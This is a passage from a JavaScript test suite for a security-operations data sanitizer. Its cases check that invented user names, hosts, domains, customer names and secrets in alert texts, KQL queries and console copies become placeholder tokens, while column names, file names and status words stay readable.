  { name: 'F r4 near misses: a Relationship Assessment line that is no job title, a place', input: 'Relationship Assessment\nFirst time sender, No prior interactions, External domain\nRelationship Assessment\nNew York, NY, USA', exact: true },
  { name: 'F r6 one-word titles and departments, a VP title; a status phrase stays; a resource group label of an everyday word stays, a short customer name in a path is CLOUD',
    input: 'Relationship Assessment\nDirector, Finance, Corporate\nRelationship Assessment\nVP Engineering, Platform, Infrastructure\nRelationship Assessment\nIncident Manager, Not Reported, No Data\nResource group: billing\nBilling approved.\n/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/acme/providers/Microsoft.Web/sites/acme-portal01',
    gone: ['Director', 'Corporate', 'VP Engineering', 'Platform', 'Infrastructure', 'Incident Manager', '/acme/', 'acme-portal01'], keep: ['Not Reported, No Data', 'Resource group: billing\nBilling approved.'] },
  { name: 'F r5 near misses: product and system senders stay readable', input: 'Sender\tRecipient\nDocuSign Notifications\tPriya Sharma\nFedEx Delivery\tPriya Sharma\nAuto Remediation\tPriya Sharma',
    keep: ['DocuSign Notifications', 'FedEx Delivery', 'Auto Remediation'], gone: ['Priya', 'Sharma'] },
];
// The SOC audit's brief of 1 Dec 2026 on file names (1.15.24, the list FILE_1201: "K" and a number, "n" a near miss, "r" the independent
// review). The FILE token type it asks for is a token-format change that waits for Naor; built here: a file or script name is never a
// SECRET, HOST or NAME token, and a person, customer or internal host inside it keeps its own token. Every value is invented.
const FILE_1201 = [
  { name: 'K1 a document name in an evidence Name column stays readable (was NAME)', input: 'Name\tType\tSHA256\nPayroll_Update.htm\tFile\t-\nQuarterly_Review 1.docx\tFile\t-', exact: true },
  { name: 'K2 a script name in a command line stays readable (was SECRET)', input: 'powershell.exe -File C:\\Scripts\\Get-MailboxPermissionsReport.ps1\ncscript.exe //nologo Example.Discovery.vbs\ncscript.exe //nologo ContosoLabs.InventoryDiscoveryCollector.vbs', exact: true },
  { name: 'K3 a program in capitals after "File name:" stays readable (was HOST)', input: 'File: toolview64.exe\nFile name: TOOLVIEW64.EXE\nImage: C:\\Tools\\toolview64.exe', exact: true },
  { name: 'K4 JSON evidence: "Name" and "FileName" keep the file name', input: '{"Evidence": [{"Name":"Payroll_Update.htm","Type":"file"}], "FileName":"Payroll_Update.htm"}', exact: true },
  { name: 'K5 public tool and vendor file names stay', input: 'Process: vmtoolsd.exe\nParent: procexp64.exe\nFILE NAME: PROCEXP64.EXE', exact: true },
  { name: 'K6 a person, the customer and an internal host inside a file name keep their tokens', input: 'User: Dana Levi\nCustomer: Northwind\nHost: WEBSRV0042\nDocument: Dana_Levi_Salary_2026.xlsx\nAttachment: Northwind_Q3_Review.pdf\nFile: backup-WEBSRV0042.log\nFile: WEBSRV0042_backup.zip',
    gone: ['Dana', 'Levi', 'Northwind', 'WEBSRV0042'], keep: ['_Salary_2026.xlsx', '_Q3_Review.pdf', '.log', '_backup.zip'] },
  { name: 'K6n near miss: a secret that ends like a file name after a key is still a secret; a link\'s internal host still a host', input: 'password=Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a.txt\nVisit https://web-srv01.corp.example.local/app/main.js',
    gone: ['Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a', 'web-srv01', 'corp.example'] },
  { name: 'K7 a user\'s profile folder before the file name is still the account', input: 'C:\\Users\\jdoe\\Downloads\\Payroll_Update.htm', gone: ['jdoe'], keep: ['\\Downloads\\Payroll_Update.htm'] },
  // The independent review of 1.15.24.
  { name: 'K r1 a person, an account or the customer as a file name under a Name, Display Name or Account label keeps its token', input: 'User: Moshe Cohen\nDisplay Name: Moshe Cohen.pdf\nUser: dana.levi\nDisplay Name: dana.levi.pdf\nName\tType\nJohn.Smith.pdf\tFile\nDana_Levi.docx\tFile\nAccount\tHost\nmcohen.ps1\tx',
    gone: ['Moshe', 'Cohen', 'dana.levi', 'John', 'Smith', 'Dana_Levi', 'mcohen'] },
  { name: 'K r2 a random secret that ends like a file is still a secret', input: 'key=Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a.ps1\nsession=aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY.json\nhttps://reports.example.local/download/Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a.pdf',
    gone: ['Zk9xQ2LmR7vT1pW8sN4bY6hJ3cF5gD0a', 'aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY'] },
  { name: 'K r3 a host under a host label that ends like a file is still a host', input: 'Hostname: WKS-FIN-022.ad.northwind.log\nDeviceName: WKS-FIN-022.txt\nWorkstation: ACC-PC-0193.cmd',
    gone: ['WKS-FIN-022', 'northwind', 'ACC-PC-0193'] },
];
// The SOC audit's brief of 30 Nov 2026 on query code and the SOC Console Tools copies (1.15.25, the list QUERY_1130: "Q" for query code, "C"
// for a console copy, "n" a near miss, "guard" a shape that already passes, "r" the independent review). Every value is invented.
const QUERY_1130 = [
  { name: 'Q1 guard: the brief\'s four query lines stay as written in a HUNT section, beside an alert that names a user and a host',
    input: '=== ALERT ===\nUser: jdoe\nHost Name: WS-FIN-07\nApp: Example Portal\n=== HUNT ===\nSigninLogs\n| project TimeGenerated, IPAddress, AppDisplayName, ClientAppUsed\nunion SigninLogs, AADNonInteractiveUserSignInLogs\n| extend Actor = tostring(InitiatedBy.user.userPrincipalName),\n| extend DevName = tostring(DeviceDetail.displayName) | where isnotempty(DevName)',
    gone: ['jdoe', 'WS-FIN-07'], keep: ['=== HUNT ===\nSigninLogs\n| project TimeGenerated, IPAddress, AppDisplayName, ClientAppUsed\nunion SigninLogs, AADNonInteractiveUserSignInLogs\n| extend Actor = tostring(InitiatedBy.user.userPrincipalName),\n| extend DevName = tostring(DeviceDetail.displayName) | where isnotempty(DevName)'] },
  { name: 'Q1b guard: the same lines pasted alone', input: '| project TimeGenerated, IPAddress, AppDisplayName, ClientAppUsed\nunion SigninLogs, AADNonInteractiveUserSignInLogs\nActor = tostring(InitiatedBy.user.userPrincipalName),\nextend DevName = tostring(DeviceDetail.displayName) | where isnotempty(DevName)', exact: true },
  { name: 'Q2 a literal compared with an account or a host column becomes its token; the column, the operator and the quotes stay',
    input: '| where Account == "jdoe" or AccountName =~ \'kdoe\' or DeviceName has "ws-fin-07"\ndataset = xdr_data | filter agent_hostname = "srv-dc-01" and actor_effective_username contains "svc-backup"\nuser.name:"ldoe" AND host.name:"ws-fin-08"\nHost: ws-fin-07',
    gone: ['jdoe', 'kdoe', 'ws-fin-07', 'srv-dc-01', 'svc-backup', 'ldoe', 'ws-fin-08'],
    must: [/^\| where Account == "USER_\d+" or AccountName =~ 'USER_\d+' or DeviceName has "(HOST_\d+)"\ndataset = xdr_data \| filter agent_hostname = "HOST_\d+" and actor_effective_username contains "USER_\d+"\nuser\.name:"USER_\d+" AND host\.name:"HOST_\d+"\nHost: \1$/], roundTrip: true },
  // The independent review of 1.15.25.
  { name: 'Q r1 every item of an in () list, != alone; a full name stays one host and domain everywhere', input: '| where Computer in ("DC01", "DC02", "DC03")\n| where Computer != "FS02"\n| where DeviceName == "ws-fin-07.corp.contoso.local"\nAlert: ws-fin-07.corp.contoso.local contacted ws-fin-07',
    gone: ['DC01', 'DC02', 'DC03', 'FS02', 'ws-fin-07', 'contoso'], must: [/in \("HOST_\d+", "HOST_\d+", "HOST_\d+"\)/, /DeviceName == "(HOST_\d+)\.(DOMAIN_\d+)"\nAlert: \1\.\2 contacted \1$/] },
  { name: 'Q r2 near misses: no query (an HTTP Host header, a config line); N/A, WORKGROUP, status words and placeholders stay', input: 'config: Host: "smtp-relay"\n| where Computer == "N/A" or TargetUserName == "n/a" or Computer == "WORKGROUP" or Account == "Inactive" or Computer == "<hostname>" or Account == "%USERNAME%"', exact: true },
  { name: 'Q r3 an in () list over several lines, or with a wildcard first, each item on its own; wildcards and escapes stay', input: '| where Computer in (\n    "DC01",\n    "DC02"\n)\n| where Computer in ("ws-*", "DC03", "w?x")\n| where Computer in ("DC06", "DC\\"07")',
    gone: ['DC01', 'DC02', 'DC03', 'DC06'], keep: ['"ws-*"', '"w?x"', '"DC\\"07"'] },
  { name: 'Q2n near misses: literals of other columns, operation names and outcomes stay', input: '| where Operation == "Add member to role" and Result == "success"\n| where ActionType == "LogonFailed" and Account == "*"\nevent.action:"logon"', exact: true },
  { name: 'C1 a Cortex XDR console copy: header, sections, END line and the table header stay; values by their field and column',
    input: '=== RAW BUNDLE: paste into the Data Sanitizer first ===\n=== CONSOLE COPY v1 · Cortex XDR · Incident · Bundle: cfc-ab12cd ===\n=== INCIDENT ===\nIncident ID: 4711\nHost Name: WS-FIN-007\nUser Name: jdoe\nSeverity: High\n=== ALERTS ===\nAlert Name\tHost\tUser\tSeverity\nSuspicious PowerShell\tWS-FIN-007\tjdoe\tHigh\nCredential Dumping\tSRV-DC-01\tsvc-backup\tCritical\n=== END · SOC Console Tools v0.1.0 · 2026-11-30 10:00 ===',
    gone: ['WS-FIN-007', 'jdoe', 'SRV-DC-01', 'svc-backup'], mustNot: [/RAW BUNDLE/],
    must: [/^=== CONSOLE COPY v1 · Cortex XDR · Incident · Bundle: cfc-ab12cd ===\n=== INCIDENT ===\nIncident ID: 4711\nHost Name: (HOST_\d+)\nUser Name: (USER_\d+)\nSeverity: High\n=== ALERTS ===\nAlert Name\tHost\tUser\tSeverity\nSuspicious PowerShell\t\1\t\2\tHigh\nCredential Dumping\tHOST_\d+\tUSER_\d+\tCritical\n=== END · SOC Console Tools v0\.1\.0 · 2026-11-30 10:00 ===$/] },
  { name: 'C2 an IronScales incident list copy: people by their columns', input: '=== CONSOLE COPY v1 · IronScales · Incident list · Bundle: cfc-ab12cd ===\n=== INCIDENTS ===\nSubject\tSender\tRecipient\tFirst reporter\tStatus\nInvoice due\tJordan Levinson\tPriya Sharma\tAlex Morgan\tOpen\n=== END · SOC Console Tools v0.1.0 · 2026-11-30 10:00 ===',
    gone: ['Jordan', 'Levinson', 'Priya', 'Sharma', 'Alex', 'Morgan'], keep: ['=== CONSOLE COPY v1 · IronScales · Incident list · Bundle: cfc-ab12cd ===\n=== INCIDENTS ===\nSubject\tSender\tRecipient\tFirst reporter\tStatus\nInvoice due\tNAME_', '\tOpen\n=== END · SOC Console Tools v0.1.0 · 2026-11-30 10:00 ==='] },
  { name: 'C3 a Sentinel incident copy', input: '=== CONSOLE COPY v1 · Microsoft Sentinel · Incident · Bundle: cfc-ab12cd ===\n=== INCIDENT ===\nTitle: Multi-stage incident involving Initial access\nOwner: Dana Levi\nEntities: WS-FIN-007, jdoe@contoso.example\n=== END · SOC Console Tools v0.1.0 · 2026-11-30 10:00 ===',
    gone: ['Dana', 'Levi', 'WS-FIN-007', 'jdoe', 'contoso'], keep: ['Title: Multi-stage incident involving Initial access\nOwner: NAME_', '=== END · SOC Console Tools v0.1.0'] },
  { name: 'C4 a Kibana JSON copy', input: '=== CONSOLE COPY v1 · Kibana · Document · Bundle: cfc-ab12cd ===\n=== JSON ===\n{"_source": {"host": {"name": "ws-fin-007"}, "user": {"name": "jdoe"}, "deviceCustomNumber2Label": "Alert Count"}}\n=== END · SOC Console Tools v0.1.0 · 2026-11-30 10:00 ===',
    gone: ['ws-fin-007', 'jdoe'], keep: ['"deviceCustomNumber2Label": "Alert Count"}}\n=== END'], must: [/\{"_source": \{"host": \{"name": "HOST_\d+"\}, "user": \{"name": "USER_\d+"\}/] },
  { name: 'C5 a Blink execution table: a host and a user named in an output cell take the tokens the copy gives them', input: '=== CONSOLE COPY v1 · Blink · Execution · Bundle: cfc-ab12cd ===\n=== INPUTS ===\nHost: WS-FIN-007\nUser: jdoe\n=== STEPS ===\nStep\tStatus\tOutput\nIsolate host\tSuccess\tWS-FIN-007 isolated\nDisable user\tSuccess\tjdoe disabled\n=== END · SOC Console Tools v0.1.0 · 2026-11-30 10:00 ===',
    gone: ['WS-FIN-007', 'jdoe'], keep: ['Step\tStatus\tOutput\nIsolate host\tSuccess\tHOST_', 'Disable user\tSuccess\tUSER_'] },
];
// Naor's KQL of 7 Dec 2026 (1.15.29): a query's column names and functions stay, one per line in a project list too, and a property
// path such as InitiatedBy.app is no domain. Made-up queries in the shape of his screenshots.
const QUERY_1207 = [
  { name: 'K1 a project list one column per line, after an extend block: no column is a USER token', input: "SigninLogs\n| where TimeGenerated > ago(7d)\n| extend\n    Country    = tostring(LocationDetails.countryOrRegion),\n    DevOS      = tostring(DeviceDetail.operatingSystem),\n    DevBrowser = tostring(DeviceDetail.browser),\n    DevName    = tostring(DeviceDetail.displayName),\n    DevCompliant = tobool(DeviceDetail.isCompliant)\n| extend DevPresent = isnotempty(DevName) or isnotempty(DevTrust)\n| mv-expand step = AuthenticationDetails\n| extend\n    AuthMethod  = tostring(step.authenticationMethod),\n    AuthResult  = tostring(step.authenticationStepResult)\n| extend IpAddress = tostring(parse_json(tostring(InitiatedBy.user)).ipAddress)\n| extend TargetResourceName = tolower(tostring(TargetResources[0].displayName))\n| project\n    TimeGenerated,\n    ResultDescription,\n    UserPrincipalName,\n    AppDisplayName,\n    ResourceDisplayName,\n    ConditionalAccessStatus,\n    RiskLevelAggregated,\n    RiskDetail,\n    CorrelationId,\n    Location,\n    DevOS,\n    DevBrowser,\n    AuthMethod,\n    AuthResult,\n    HttpMethod,\n    ListenerName,\n    BackendPoolName,\n    TimeTaken\n| order by TimeGenerated desc", exact: true },
  { name: 'K2 a project list one per line under City, State, Country: no column is a GEO token', input: "SigninLogs\n| project\n    TimeGenerated,\n    IPAddress,\n    City,\n    State,\n    Country,\n    AuthStepTime,\n    AuthSucceeded,\n    AuthMethod,\n    AuthMethodDetail,\n    AuthRequirement,\n    AuthResult,\n    AuthResultDetail,\n    DevState,\n    UserAgent,\n    ResultType,\n    ResultDescription,\n    UserPrincipalName,\n    AppDisplayName\n| order by TimeGenerated desc, AuthStepTime asc", exact: true },
  { name: 'K3 a property path in a function call (InitiatedBy.app) is no domain; parse_json and tolower stay',
    input: '| extend IpAddress = iff(isnotempty(tostring(parse_json(tostring(InitiatedBy.user)).ipAddress)), tostring(parse_json(tostring(InitiatedBy.app)).ipAddress), "")\n| extend TargetResourceName = tolower(tostring(TargetResources.[0].displayName))', exact: true },
  { name: 'K4 the same query still masks a literal compared with an account column, and a real domain in it',
    input: '| where UserPrincipalName == "jdoe@contoso.example"\n| project\n    TimeGenerated,\n    UserPrincipalName,\n    AppDisplayName',
    gone: ['jdoe', 'contoso'], keep: ['| project\n    TimeGenerated,\n    UserPrincipalName,\n    AppDisplayName'] },
  { name: 'K5 near miss: a real CSV with a header row still gives its accounts and hosts',
    input: 'UserPrincipalName,DeviceName\njdoe@contoso.example,WS-FIN-07\nkroe@contoso.example,WS-FIN-08', gone: ['jdoe', 'kroe', 'WS-FIN-07', 'WS-FIN-08'] },
  { name: 'K6 near miss: a domain written in a sentence with capitals stays a domain', input: 'The phishing page was hosted on ContosoShop.app last week.', gone: ['ContosoShop'] },
  // Independent review of 1.15.29: in parentheses, in a markdown row, a one-column export.
  { name: 'K7 near misses: a CamelCase domain in parentheses or a markdown row stays a domain',
    input: 'The phishing page (ContosoShop.com) was taken down.\nBlocked (ContosoShop.com, FabrikamPay.net).\n| ContosoShop.com, FabrikamPay.net | phishing |', gone: ['ContosoShop', 'FabrikamPay'] },
  { name: 'K8 near miss: a one-column export (a name and a comma, then its values) is still a table',
    input: 'Export of the affected accounts\nAccount,\nqzx7k,\nvbn9p,', gone: ['qzx7k', 'vbn9p'] },
  { name: 'K9 a project list one per line, not indented, under its operator: no column is a token',
    input: '| project\nTimeGenerated,\nCountry,\nUserPrincipalName', exact: true },
];
// The suite's brief of 8 Dec 2026 (MTE tickets, 1.15.29): a leak alert's card rows and its table of found credentials copied with the
// key glued to the value, the customer's short name glued into requester and group names, and a threat-intel platform's alert link.
// Made-up stand-ins only.
const MTE_1208 = [
  { name: 'M1 card rows glued to their values (Login page, Customer entities, Matched term): the plain row\'s DOMAIN token, the label kept',
    input: 'Login page: portal.contoso.com\nLogin pageportal.contoso.com\nCustomer entitiescontoso.com, portal.contoso.com\nMatched termportal.contoso.com',
    gone: ['contoso'], must: [/^Login page DOMAIN_\d+$/m, /^Customer entities DOMAIN_\d+, DOMAIN_\d+$/m, /^Matched term DOMAIN_\d+$/m],
    check: o => { const t = (o.match(/^Login page: (DOMAIN_\d+)$/m) || [])[1]; return t && o.split(t).length === 5 ? '' : 'portal host has more than one token'; } },
  { name: 'M2 a table of found credentials glued (email, domain, password): the address is the plain address\'s USER token',
    input: 'emailj.doe77@fabrikam-mail.example\tdomainfabrikam-mail.com\tpassword********\nLeaked account: j.doe77@fabrikam-mail.example',
    gone: ['j.doe77'], must: [/^email USER_\d+\tdomain DOMAIN_\d+\tpassword\*{8}$/m],
    check: o => { const a = o.match(/USER_\d+/g) || []; return a.length === 2 && a[0] === a[1] ? '' : 'two tokens ' + a.join(' '); } },
  { name: 'M3 the table row after a label of its own ("BOT table: emailj.doe77@…"), a cell of another kind after it',
    input: 'BOT table: emailj.doe77@fabrikam-mail.example\tdomainfabrikam-mail.com\tCombolist 2026\nSender domain: fabrikam-mail.com',
    gone: ['j.doe77', 'fabrikam'], must: [/^BOT table: email USER_\d+\tdomain (DOMAIN_\d+)\tCombolist 2026$/m],
    check: o => { const d = o.match(/DOMAIN_\d+/g) || []; return d.length === 2 && d[0] === d[1] ? '' : 'two domain tokens ' + d.join(' '); } },
  { name: 'M4 near miss: a cell of one key alone stays one name (a site called domaintools)',
    input: 'domaintools.com\tblocked\nLogin: jroe1', must: [/^DOMAIN_\d+\tblocked$/m] },
  // Independent review of 1.15.29: one-word keys on two rows, file names, a process list, a host whose first word is a key.
  { name: 'M4b near misses: public tools on two rows, file names of key words, a process list stay as 1.15.28 gave them',
    input: 'urlscan.io\tclean\ndomaintools.com\tclean\nFiles found:\nurls.txt\npasswords.txt\nFile: usernames.csv\nImage\tPID\nLoginUI.exe\t4321\nurlmon.dll\t4321',
    must: [/^DOMAIN_\d+\tclean\nDOMAIN_\d+\tclean$/m, /^urls\.txt\npasswords\.txt\nFile: usernames\.csv$/m, /^LoginUI\.exe\t4321\nurlmon\.dll\t4321$/m] },
  { name: 'M4c near miss: a site whose name starts with a key word keeps one token in its field and its link',
    input: 'Site: loginportal.contoso.com\nFile: passwords.txt\nopened https://loginportal.contoso.com/sso',
    check: o => { const a = (o.match(/^Site: (DOMAIN_\d+)$/m) || [])[1]; return a && o.includes('https://' + a + '/sso') ? '' : 'two tokens'; } },
  { name: 'M5 the customer\'s short name in a subject, a requester\'s and a group\'s name glued by an underscore: one ORG token',
    input: 'Organization: Contoso Holdings Ltd\nLogin page: portal.contoso.com\nSubject: MTE Alert (Contoso) - Leak of Contoso customer credentials\nSocMonitor_Contoso commented\nOther tabs: Contoso_devices_keepalive - DSM agent offline',
    gone: ['Contoso'], roundTrip: true,
    check: o => { const t = (o.match(/MTE Alert \((ORG_\d+)\)/) || [])[1]; return t && o.includes('SocMonitor_' + t + ' commented') && o.includes(t + '_devices_keepalive') ? '' : 'short name ' + t; } },
  // Restore gives the name back in the case's spelling (Contoso), as for any value of the case written in capitals elsewhere.
  { name: 'M5b the short name in capitals or small letters glued by an underscore: the same ORG token',
    input: 'Customer entities: contoso.com\nOrganization: Contoso Holdings Ltd\nSubject: MTE Alert (Contoso)\nQueue SOC_CONTOSO_Alerts\ngroup contoso_dsm_keepalive\nlog SocMonitor_Contoso.log',
    gone: ['Contoso'],
    check: o => { const t = (o.match(/MTE Alert \((ORG_\d+)\)/) || [])[1]; return t && o.includes('SOC_' + t + '_Alerts') && o.includes('group ' + t + '_dsm_keepalive') && o.includes('log SocMonitor_' + t + '.log') ? '' : 'short name ' + t; } },
  { name: 'M6 the customer\'s site only glued to its row: the short name in the subject is still the customer\'s',
    input: 'Organization: Contoso Holdings Ltd\nSubject: MTE Alert (Contoso)\nLogin pageportal.contoso.com\nCustomer entitiescontoso.com',
    gone: ['Contoso'], must: [/^Subject: MTE Alert \(ORG_\d+\)$/m] },
  { name: 'M7 a threat-intel platform\'s alert link: the organization\'s and the alert\'s numbers are ID_REF, also as the alert\'s reference',
    input: 'INDICATORS: https://intel.threatvendor-example.io/org/48213/alerts/99812, portal.contoso.com\nintel.threatvendor-example.io/org/48213/alerts/99812\nAlert 99812 was raised.',
    gone: ['48213', '99812'], must: [/\/org\/ID_REF_\d+\/alerts\/ID_REF_\d+, DOMAIN_\d+$/m, /^Alert ID_REF_\d+ was raised\.$/m] },
  { name: 'M8 External domains off: the platform\'s host stays readable, its numbers are still ID_REF', opts: EXT_OFF,
    input: 'Alert link: https://intel.threatvendor-example.io/org/48213/alerts/99812.',
    must: [/^Alert link: https:\/\/intel\.threatvendor-example\.io\/org\/ID_REF_\d+\/alerts\/ID_REF_\d+\.$/] },
  { name: 'M7b the organization\'s number after its label and in prose, a link at a sentence\'s end: the link\'s ID_REF',
    input: 'Organization ID: 48213\nThe tenant 48213 raised alert 99812.\nLink: https://intel.threatvendor-example.io/org/48213/alerts/99812\nSee https://intel.threatvendor-example.io/org/48213.',
    gone: ['48213', '99812'], must: [/^See https:\/\/DOMAIN_\d+\/org\/ID_REF_\d+\.$/m] },
  { name: 'M7c near misses: an AWS account in its console link stays the ARN\'s CLOUD token; a year after /events/ stays',
    input: 'arn:aws:iam::123456789012:root\nhttps://us-east-1.console.aws.amazon.com/organizations/v2/home/accounts/123456789012\nNext https://intel.threatvendor-example.io/org/48213/events/2024/12',
    gone: ['123456789012', '48213'], mustNot: [/ID_REF_\d+(?=.*\n.*accounts)/], must: [/accounts\/CLOUD_\d+$/m, /\/events\/2024\/12$/m] },
  { name: 'M9 near misses: a year after /customers/, a name after /orgs/, a defanged indicator stay as written', opts: EXT_OFF,
    input: 'https://blog.example.com/customers/2024/story\nhttps://github.com/orgs/example/people\nIOC hxxps://intel[.]threatvendor-example[.]io/org/48213/alerts/99812', exact: true },
];
// The SOC audit's brief of 10 Dec 2026 (1.15.31): the Zendesk SOC Suite's stable customer code after "code:" on the bundle's Family line
// stays readable, and the organization's name beside it keeps its token without the " ·" that separates them. Made-up values only.
const CUST_1210 = [
  { name: 'C1 the Family line of a bundle: the customer code stays, the organization is ORG, the " · " stays between them',
    input: '=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===\nFamily: Identity sign-in risk | Platform: Microsoft Sentinel | Customer: Fabrikam · code: cust-k7q2\nUser: jdoe@contoso.example\nFabrikam asked for the block.',
    gone: ['Fabrikam', 'jdoe'], keep: ['code: cust-k7q2', 'Bundle: cfc-ab12cd'], must: [/\| Customer: (ORG_\d+) · code: cust-k7q2\n/, /\n(ORG_\d+) asked for the block\.$/] },
  { name: 'C1 codes of 4 to 6 characters, a label in capitals: kept; the organization\'s token is the same as without the code',
    input: 'Customer: Fabrikam · code: cust-a1b2c3\nCode: cust-9x8w\nFabrikam confirmed.', gone: ['Fabrikam'], keep: ['code: cust-a1b2c3', 'Code: cust-9x8w'],
    must: [/^Customer: (ORG_\d+) · code: cust-a1b2c3\nCode: cust-9x8w\n\1 confirmed\.$/] },
  { name: 'C1n near misses: a host named cust-… under a host label, a code glued to a domain or longer than 6 keep their tokens',
    input: 'Hostname: cust-web1\nTarget: cust-web1 was isolated\ncode: cust-k7q2.corp.contoso.example\ncode: cust-k7q2abcd9',
    gone: ['cust-web1', 'cust-k7q2.corp', 'cust-k7q2abcd9'] },
  // Independent review of 1.15.31, round 1.
  { name: 'C2 review: a middle dot with no space or with no-break spaces still ends the organization; the code stays',
    input: 'Customer: Fabrikam·code: cust-k7q2\nCustomer: Fabrikam\u00a0·\u00a0code: cust-k7q2\nFabrikam ok', gone: ['Fabrikam'],
    must: [/^Customer: (ORG_\d+)·code: cust-k7q2\nCustomer: \1\u00a0·\u00a0code: cust-k7q2\n\1 ok$/] },
  { name: 'C2 review round 2: a narrow no-break space around the dot: the organization is ORG, the code stays',
    input: 'Customer: Fabrikam\u202f·\u202fcode: cust-k7q2', gone: ['Fabrikam'], keep: ['code: cust-k7q2'] },
  { name: 'C2 review: two organizations joined by a spaced dot stay one value, as before',
    input: 'Customer: Contoso · Fabrikam\nOrganization: Woodgrove Bank · Litware', gone: ['Contoso', 'Fabrikam', 'Woodgrove', 'Litware'] },
  { name: 'C2 review: "code:" after another word, or a code the paste also names as a host, keeps its token',
    input: 'Auth code: cust-pw99\nHostname: cust-k7q2\nCustomer: Fabrikam · code: cust-k7q2', gone: ['cust-pw99', 'cust-k7q2', 'Fabrikam'] },
  { name: 'C2 review: a company name of eleven words before Ltd, and a sign-in location after 44 spaces, as before 1.15.31',
    input: 'Vendor: Global Logistics Shipping And Freight Forwarding Services Of Northern Europe Ltd\n' + ' '.repeat(44) + 'Sign-in location: Kleinstadt (Musterkreis), Baden-Wuerttemberg, DE',
    gone: ['Global', 'Logistics', 'Kleinstadt', 'Musterkreis'] },
];
// The mistakes report of 16 Dec 2026 (1.15.32): a query's column list, several names a line with a trailing comma, was read as a CSV
// table, so a column name under "ResourceGroup" became a CLOUD token; and a Watch List term hit a function's name in a query line
// (HOST). Made-up names in the shape of the report's look-alikes.
const MIST_1216 = [
  { name: 'D1 a column list several names a line under a pipe line: no column name is a CLOUD token',
    input: '| project\n    Category, OperationName, Resource, ResourceGroup, ResourceId, ResourceProvider, ResourceType,\n    SourceSystem, SubscriptionId, TenantId, TimeGenerated, Type, _ResourceId,\n    ErrorInfo_s, Host_s, clientStatus_s, qorvanDelimo_m, clientIp_s, wafPolicyRule_s, clientPort_s,\n    domain_s, edgeActionsRuleType_s, edgeActionsStatusCode_s, endpoint_s, dhost,\n    httpMethod_s, httpStatusCode_d, httpStatusDetails_s, httpVersion_s,', exact: true },
  { name: 'D2 a one-line column list with a short suffixed name (word_x), after an earlier list in the case: stays readable',
    pre: ['| project\n    Category, Resource, ResourceGroup, ResourceId,\n    TimeGenerated, Type, TenantId, _ResourceId,\n    clientIp_s, set_w, fax_r, requestUri_s,'],
    input: '    originIp_s, originHost_s, originUrl_s, set_w, fax_r, requestUri_s, requestProtocol_s,\n    hug_j                   = column_ifexists(\'hug_j\', \'\'),', exact: true },
  { name: 'D3 near miss: a real CSV export with a ResourceGroup column, not indented, still gives its resource group',
    input: 'Category,ResourceGroup,ResourceId\nAudit,rg-fin-prod-07,/subscriptions/x\nAudit,rg-hr-dev-02,/subscriptions/y', gone: ['rg-fin-prod-07', 'rg-hr-dev-02'] },
  { name: 'D4 a Watch List term that is a function name in a query line stays readable there, and is still masked in prose',
    terms: 'zelvorn_pak = HOST\nquimtar = HOST\nbrelix_onu = HOST',
    input: '| extend IpAddress = iff(isnotempty(zelvorn_pak(tostring(InitiatedBy.user)).ipAddress), "", "")\n| where quimtar(UserPrincipalName) == quimtar("x")\n| extend Steps = brelix_onu(Details)\nThe server quimtar and zelvorn_pak were rebooted.',
    keep: ['zelvorn_pak(tostring', 'quimtar(UserPrincipalName) == quimtar("x")', 'brelix_onu(Details)'], must: [/The server HOST_\d+ and HOST_\d+ were rebooted\./] },
  { name: 'D5 near miss: a Watch List host before a parenthesis outside a query line is still masked',
    terms: 'quimtar = HOST', input: 'Ping quimtar(203.0.113.9) failed.', gone: ['quimtar'] },
  { name: 'D6 a host the case already holds (an earlier paste) is not swept into a function name of a later query',
    pre: ['Hostname: vexdorap\nAction: isolated'], input: '| extend Name = vexdorap(DeviceName)\nvexdorap was isolated.',
    keep: ['vexdorap(DeviceName)'], gone: ['vexdorap was'] },
  // Independent review of 1.15.32: an indented export after a greeting or a markdown row, and pipes that are no Kusto query.
  { name: 'D7 near miss: an indented CSV with trailing commas after a greeting or a markdown row is still a table',
    input: 'Hi team,\n    DeviceName, AccountName, ResourceGroup,\n    wkstn-fin-042, qzjdoe, rg-payments-prod,\n\n| report |\n    DeviceName, AccountName, ResourceGroup,\n    wkstn-hr-017, vbkroe, rg-hr-dev-02,',
    gone: ['wkstn-fin-042', 'qzjdoe', 'rg-payments-prod', 'wkstn-hr-017', 'vbkroe', 'rg-hr-dev-02'] },
  { name: 'D8 near misses: a Watch List term before "(" on a markdown row, a shell or Splunk pipe, in quotes, with a space, or an IP term, is still masked',
    terms: 'quimtar = HOST\nzelvorn = CUSTOMER\n203.0.113.50 = IP',
    input: '| quimtar(prod) | up |\n  | quimtar(1234) running\n| eval a=1 | where quimtar(y)\n| where AccountDisplayName == "zelvorn(EMEA)"\n| where Name == \'zelvorn(old)\'\n| where Account == zelvorn (EMEA)\n| where IPAddress == 203.0.113.50(x)',
    gone: ['quimtar', 'zelvorn', '203.0.113.50'] },
  // Independent review of 1.15.32, round 2: an operator word in a markdown cell, a shell's sort or filter, prose after a pipe, a comment.
  { name: 'D9 near misses: "| Order |", "| sort -u", "| filter", "| Limit reached", a // comment: a Watch List term before "(" is still masked',
    terms: 'quimtar = HOST',
    input: '| Order | quimtar(EMEA) |\n| sort -u quimtar(x)\n| filter quimtar(x)\n| Limit reached for quimtar(x)\n| where x > 1 // ticket for quimtar(EMEA)',
    gone: ['quimtar'] },
  { name: 'D10 near miss: names, then a row of values under a query line, is still a table (the row\'s values are tokens)',
    input: '| project\n    DeviceName, ResourceGroup,\n    wkstn-fin-042, rg-payments-prod,', gone: ['wkstn-fin-042', 'rg-payments-prod'] },
];
const FIX_1155 = [
  { name: '1155.1 CloudTrail: an ARN whose resource is a learned user name: the account a CLOUD token, the user its own token',
    input: '{"userIdentity":{"type":"IAMUser","arn":"arn:aws:iam::123456789012:user/svc-scan"},"userName":"svc-scan"}',
    gone: ['123456789012', 'svc-scan'], must: [/"arn":"arn:aws:iam::CLOUD_\d+:user\/USER_\d+"/] },
  { name: '1155.2 a labelled account and its IAM ARN',
